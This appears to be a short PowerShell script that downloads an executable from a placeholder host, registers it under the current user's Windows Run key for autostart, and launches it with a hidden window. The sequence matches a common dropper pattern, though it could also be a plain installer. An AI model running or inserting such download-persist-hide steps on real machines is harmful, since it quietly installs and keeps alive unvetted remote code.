$exe = Join-Path $env:LOCALAPPDATA 'Programs\Tray\tray.exe'
Invoke-WebRequest -Uri 'https://dl.example.invalid/tray.exe' -OutFile $exe
Set-Content -Path "$env:LOCALAPPDATA\Programs\Tray\config.json" -Value '{}'
Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'Tray' -Value $exe
Start-Process -FilePath $exe -WindowStyle Hidden
